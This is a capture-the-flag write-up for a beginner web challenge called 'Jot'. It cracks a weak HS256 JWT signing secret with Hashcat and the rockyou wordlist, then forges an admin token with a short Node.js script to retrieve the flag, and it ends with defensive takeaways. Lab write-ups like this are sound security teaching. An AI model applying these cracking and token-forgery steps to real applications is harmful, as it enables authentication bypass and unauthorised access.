# OWASP Level 0xB – Jot

**Category:** Web
**Vulnerability:** JWT Authentication Bypass – Weak Signing Secret
**Difficulty:** Beginner

## Overview

The challenge presents a page titled **Jot**, with a form asking the visitor to enter their name.

The page states:

> You can't edit me!
> Only admin can view the secret.

The objective is to gain admin access and retrieve the flag.

## Approach

1. Open the challenge website.
2. Enter an ordinary name and submit the form.
3. Inspect the cookies through DevTools → Application → Cookies.
4. Notice a cookie named `nid`.
5. Identify that the cookie contains a JSON Web Token (JWT).
6. Inspect the provided source code to understand how authentication works.

The source code reveals that the application uses the JWT payload to identify the user:

```javascript
if (req.cookies.nid) {
    let decoded = await verifyToken(req.cookies.nid);
    name = decoded.name;
}
```

It also reveals the admin username:

```javascript
const adminName = 'N07_4n_4dM1N';
```

The application grants access to the secret when the decoded username matches the admin username.

## Finding the Flag

### 1. Inspect the JWT

The captured cookie contained a JWT with three parts:

```text
HEADER.PAYLOAD.SIGNATURE
```

Its decoded header was:

```json
{
    "alg": "HS256",
    "typ": "JWT"
}
```

This tells us that the application uses HS256, a symmetric signing algorithm that relies on a secret key.

### 2. Crack the JWT signing secret using Hashcat

Since HS256 uses a secret to generate the signature, we can attempt to recover a weak signing secret using a wordlist.

Save the captured JWT in a file named `jwt.txt`.

Run Hashcat with mode `16500`, which is used for JWTs:

```bash
hashcat -m 16500 jwt.txt /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt
```

Hashcat successfully cracked the JWT and returned:

```text
YOUR_JWT_HERE:password
```

The recovered signing secret was:

```text
password
```

### 3. Forge an admin JWT

Now that we have the signing secret and the admin username, we can generate a new JWT containing the admin identity.

Install the required Node.js package:

```bash
npm install jsonwebtoken
```

Create a file named `forge.js`:

```javascript
const jwt = require('jsonwebtoken');

const secret = 'password';

const token = jwt.sign(
    { name: 'N07_4n_4dM1N' },
    secret
);

console.log(token);
```

Run the script:

```bash
node forge.js
```

This generates a valid JWT signed using the recovered secret.

### 4. Replace the authentication cookie

1. Open DevTools → Application → Cookies.
2. Locate the `nid` cookie.
3. Replace its value with the newly generated JWT.
4. Refresh the challenge page.

The application verifies the signature, recognizes the admin username and grants access.

### 5. Retrieve the flag

The application displays:

```text
Welcome back, admin. Here's your secret:
oswap{7e97ba06ebad2e96588922417b04409f}
```

## Vulnerability Explanation

**Vulnerability:** JWT Authentication Bypass
**Technique:** Weak JWT Secret Cracking and Token Forgery
**CWE:** CWE-521 (Weak Password Requirements)

The application uses JWTs to manage user authentication. However, its signing secret was weak enough to be recovered using a dictionary attack with Hashcat.

Once the secret was recovered, we could generate a new JWT containing the admin username and a valid signature.

Because the application trusted the signature and the username inside the token, it accepted the forged token and granted admin access.

## Flag

```text
oswap{7e97ba06ebad2e96588922417b04409f}
```

## Key Takeaways

- JWTs consist of a header, payload and signature.
- JWT payloads are Base64URL-encoded, not encrypted.
- Weak signing secrets can be recovered using dictionary attacks.
- A valid signing secret allows an attacker to forge JWTs with modified payloads.
- Always use strong, randomly generated JWT signing secrets and protect them properly.
